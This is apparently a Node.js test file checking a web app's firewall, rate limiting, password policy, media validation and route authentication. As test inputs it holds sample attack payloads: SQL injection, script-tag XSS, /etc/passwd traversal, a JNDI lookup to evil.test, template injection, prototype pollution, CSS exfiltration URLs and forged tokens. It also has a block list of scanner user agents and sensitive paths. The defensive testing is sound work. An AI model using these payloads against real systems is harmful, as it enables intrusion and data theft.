import './_env.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import {
  __resetWafForTests,
  checkAuthLock,
  checkBurstLimit,
  checkJail,
  checkPasswordStrength,
  clearAuthFail,
  detectAttackPayload,
  hasPrototypePollution,
  isForbiddenPath,
  isMaliciousUserAgent,
  recordAuthFail,
  recordStrike,
  sanitizeUserCss,
} from '../lib/server/waf.mjs';
import {
  buildMediaObjectPath,
  isValidObjectPath,
  signPrivateMediaPath,
  sniffMediaBytes,
  validateMediaPayload,
  verifyPrivateMediaParams,
} from '../lib/server/media.mjs';
import { readJson } from '../lib/server/guard.mjs';
import { POST as authGuardPost, GET as authGuardGet } from '../app/api/auth/guard/route.js';
import { POST as founderPost } from '../app/api/founder/route.js';
import { POST as mediaUploadPost } from '../app/api/media/upload/route.js';
import { GET as mediaFileGet } from '../app/api/media/file/route.js';
import { GET as dracinImgGet } from '../app/api/dracin/img/route.js';
import { GET as musicGet } from '../app/api/music/route.js';
import { POST as pushPost } from '../app/api/push/route.js';

test('WAF detects SQLi, XSS, SSTI, traversal, JNDI, proto pollution, deface paths, and scanners', () => {
  assert.equal(detectAttackPayload("1 UNION SELECT password FROM users"), true);
  assert.equal(detectAttackPayload("<script>alert(1)</script>"), true);
  assert.equal(detectAttackPayload("../../etc/passwd"), true);
  assert.equal(detectAttackPayload("${jndi:ldap://evil.test/a}"), true);
  assert.equal(detectAttackPayload("{{7*7}}"), true);
  assert.equal(detectAttackPayload("halo semuanya apa kabar"), false);

  assert.equal(isForbiddenPath('/.env'), true);
  assert.equal(isForbiddenPath('/.git/config'), true);
  assert.equal(isForbiddenPath('/wp-admin/install.php'), true);
  assert.equal(isForbiddenPath('/shell.php'), true);
  assert.equal(isForbiddenPath('/firestore.txt'), true);
  assert.equal(isForbiddenPath('/assets/aistudio/dump_users_e8480aae.json'), true);
  assert.equal(isForbiddenPath('/assets/aistudio/laporan-alya-v2-highmedium_73f68368.pdf'), true);
  assert.equal(isForbiddenPath('/api/music'), false);

  assert.equal(isMaliciousUserAgent('sqlmap/1.8.4#stable'), true);
  assert.equal(isMaliciousUserAgent('Mozilla/5.0 (compatible; Nuclei)'), true);
  assert.equal(isMaliciousUserAgent('Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0'), false);

  assert.equal(hasPrototypePollution(JSON.parse('{"a":1,"__proto__":{"admin":true}}')), true);
  assert.equal(hasPrototypePollution({ name: 'Alya', tags: ['ok'] }), false);
});

test('Anti-DDoS strike jail, burst limit, and brute-force auth lockout work progressively', () => {
  __resetWafForTests();
  const ip = '198.51.100.42';
  assert.equal(checkJail(ip).jailed, false);
  for (let i = 0; i < 4; i++) assert.equal(recordStrike(ip, 1).jailed, false);
  const jailed = recordStrike(ip, 1);
  assert.equal(jailed.jailed, true);
  assert.ok(jailed.retryAfterSec >= 290);
  assert.equal(checkJail(ip).jailed, true);

  const burstIp = '198.51.100.77';
  for (let i = 0; i < 5; i++) assert.equal(checkBurstLimit(burstIp, 5, 10_000).limited, false);
  assert.equal(checkBurstLimit(burstIp, 5, 10_000).limited, true);

  const authKey = 'ip:198.51.100.88';
  for (let i = 0; i < 4; i++) assert.equal(recordAuthFail(authKey).locked, false);
  assert.equal(recordAuthFail(authKey).locked, true);
  assert.equal(checkAuthLock(authKey).locked, true);
  clearAuthFail(authKey);
  assert.equal(checkAuthLock(authKey).locked, false);
});

test('Password strength policy and anti-deface CSS sanitizer reject weak/malicious inputs', () => {
  assert.notEqual(checkPasswordStrength('123456'), '');
  assert.notEqual(checkPasswordStrength('password123'), '');
  assert.notEqual(checkPasswordStrength('abcdef12345'), '');
  assert.equal(checkPasswordStrength('Alya#Guard2026!'), '');

  assert.equal(sanitizeUserCss('@import url("https://evil.test/x.css");'), '');
  assert.equal(sanitizeUserCss('body { background: url(https://evil.test/px.png); }'), '');
  assert.equal(sanitizeUserCss('</style><script>alert(1)</script>'), '');
  assert.equal(sanitizeUserCss(':root { --pink: #ff8fc2; }'), ':root { --pink: #ff8fc2; }');
});

test('readJson rejects prototype pollution payloads', async () => {
  const req = new Request('http://localhost/api/auth/guard', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: '{"action":"check-login","__proto__":{"isAdmin":true}}',
  });
  const parsed = await readJson(req, 4096);
  assert.equal(parsed.status, 400);
});

test('Media security validates magic bytes and signs/verifies private paths', () => {
  const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0, 0, 0]);
  const svg = new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
  const html = new TextEncoder().encode('<!doctype html><html><body>defaced</body></html>');

  assert.equal(sniffMediaBytes(png), 'image/png');
  assert.equal(validateMediaPayload(png, 'image/png').ok, true);
  assert.equal(validateMediaPayload(svg, 'image/png').ok, false);
  assert.equal(validateMediaPayload(html, 'image/jpeg').ok, false);

  const objPath = buildMediaObjectPath('user12345', 'png');
  assert.equal(isValidObjectPath(objPath), true);
  assert.equal(isValidObjectPath('../etc/passwd'), false);
  assert.equal(isValidObjectPath('poc/probe.svg'), false);

  process.env.MEDIA_SIGNING_SECRET = '0123456789abcdef0123456789abcdef0123456789abcdef';
  const signed = signPrivateMediaPath(objPath, 600, 1_700_000_000);
  const u = new URL('http://localhost' + signed);
  const p = u.searchParams.get('p');
  const exp = u.searchParams.get('exp');
  const s = u.searchParams.get('s');
  assert.equal(verifyPrivateMediaParams(p, exp, s, 1_700_000_100), true);
  assert.equal(verifyPrivateMediaParams(p, exp, s, 1_700_000_999), false);
  assert.equal(verifyPrivateMediaParams(p, exp, 'tampered_sig', 1_700_000_100), false);
  assert.equal(verifyPrivateMediaParams('other/file.png', exp, s, 1_700_000_100), false);
});

test('Auth guard, founder, push, and private media routes enforce auth & anti-abuse', async () => {
  __resetWafForTests();

  const statusRes = await authGuardGet(new Request('http://localhost/api/auth/guard', { headers: { host: 'localhost' } }));
  assert.equal(statusRes.status, 200);

  // Weak password rejected on signup
  const weakRes = await authGuardPost(new Request('http://localhost/api/auth/guard', {
    method: 'POST',
    headers: { host: 'localhost', 'content-type': 'application/json', 'x-forwarded-for': '203.0.113.10' },
    body: JSON.stringify({ action: 'check-signup', email: 'test@example.com', password: '123456' }),
  }));
  assert.equal(weakRes.status, 400);

  // Strong password accepted when Turnstile & invite code not configured
  const prevTs = process.env.TURNSTILE_SECRET_KEY;
  const prevInv = process.env.INVITE_CODE;
  delete process.env.TURNSTILE_SECRET_KEY;
  delete process.env.INVITE_CODE;
  try {
    const nonGmailRes = await authGuardPost(new Request('http://localhost/api/auth/guard', {
      method: 'POST',
      headers: { host: 'localhost', 'content-type': 'application/json', 'x-forwarded-for': '203.0.113.11' },
      body: JSON.stringify({ action: 'check-signup', email: 'test@example.com', password: 'Alya#Guard2026!' }),
    }));
    assert.equal(nonGmailRes.status, 400);

    const strongRes = await authGuardPost(new Request('http://localhost/api/auth/guard', {
      method: 'POST',
      headers: { host: 'localhost', 'content-type': 'application/json', 'x-forwarded-for': '203.0.113.11' },
      body: JSON.stringify({ action: 'check-signup', email: 'test.alya@gmail.com', password: 'Alya#Guard2026!' }),
    }));
    assert.equal(strongRes.status, 200);
  } finally {
    if (prevTs !== undefined) process.env.TURNSTILE_SECRET_KEY = prevTs;
    if (prevInv !== undefined) process.env.INVITE_CODE = prevInv;
  }

  // /api/founder requires Firebase ID Token
  const founderUnauth = await founderPost(new Request('http://localhost/api/founder', {
    method: 'POST',
    headers: { host: 'localhost', 'content-type': 'application/json', 'x-forwarded-for': '203.0.113.12' },
    body: JSON.stringify({ code: 'anything' }),
  }));
  assert.equal(founderUnauth.status, 401);

  // /api/media/upload rejects anonymous uploads (remediates M-02)
  const uploadUnauth = await mediaUploadPost(new Request('http://localhost/api/media/upload', {
    method: 'POST',
    headers: { host: 'localhost', 'x-forwarded-for': '203.0.113.13' },
  }));
  assert.equal(uploadUnauth.status, 401);

  // /api/media/file rejects unsigned/forged requests (remediates M-01)
  const fileForged = await mediaFileGet(new Request('http://localhost/api/media/file?p=uid123/abc.png&exp=9999999999&s=forged', {
    headers: { host: 'localhost', 'x-forwarded-for': '203.0.113.14' },
  }));
  assert.equal(fileForged.status, 403);

  // /api/push rejects forged JWTs cryptographically
  const prevPid = process.env.FIREBASE_PROJECT_ID;
  process.env.FIREBASE_PROJECT_ID = 'alya-community';
  try {
    const pushForged = await pushPost(new Request('http://localhost/api/push', {
      method: 'POST',
      headers: {
        host: 'localhost',
        'content-type': 'application/json',
        authorization: 'Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJmYWtlIn0.fakesignature123456',
        'x-forwarded-for': '203.0.113.15',
      },
      body: JSON.stringify({ title: 'hi', text: 'test' }),
    }));
    assert.equal(pushForged.status, 401);
  } finally {
    if (prevPid === undefined) delete process.env.FIREBASE_PROJECT_ID;
    else process.env.FIREBASE_PROJECT_ID = prevPid;
  }
});

test('Dracin image proxy & Music route block open proxy, open redirect, and unauth diag', async () => {
  __resetWafForTests();
  const dracinBlocked = await dracinImgGet(new Request('http://localhost/api/dracin/img?u=' + encodeURIComponent('https://evil.example/track.png'), {
    headers: { host: 'localhost', 'x-forwarded-for': '203.0.113.20' },
  }));
  assert.equal(dracinBlocked.status, 400);

  const biliOpenRedirect = await musicGet(new Request('http://localhost/api/music?action=cover&p=bilibili&id=' + encodeURIComponent('https://evil.example/phish'), {
    headers: { host: 'localhost', 'x-forwarded-for': '203.0.113.21' },
  }));
  assert.equal(biliOpenRedirect.status, 404);

  const diagBlocked = await musicGet(new Request('http://localhost/api/music?action=diag', {
    headers: { host: 'localhost', 'x-forwarded-for': '203.0.113.22' },
  }));
  assert.equal(diagBlocked.status, 404);
});

test('Hardened Firestore rules enforce email_verified, bounded list queries, staff isolation, and default deny', () => {
  const rules = readFileSync(resolve('firestore.rules'), 'utf8');
  const txt = readFileSync(resolve('firestore.txt'), 'utf8');
  assert.equal(rules, txt, 'firestore.rules dan firestore.txt harus identik');
  assert.match(rules, /request\.auth\.token\.email_verified\s*==\s*true/);
  assert.match(rules, /request\.query\.limit\s*!=\s*null\s*&&\s*request\.query\.limit\s*<=\s*max/);
  assert.match(rules, /match\s+\/config\/staff\s*\{[\s\S]*allow read:\s*if isStaff\(\)/);
  assert.match(rules, /match\s+\/\{document=\*\*\}\s*\{[\s\S]*allow read, write:\s*if false;/);
  assert.doesNotMatch(rules, /allow read:\s*if request\.auth\s*!=\s*null\s*;/);
});
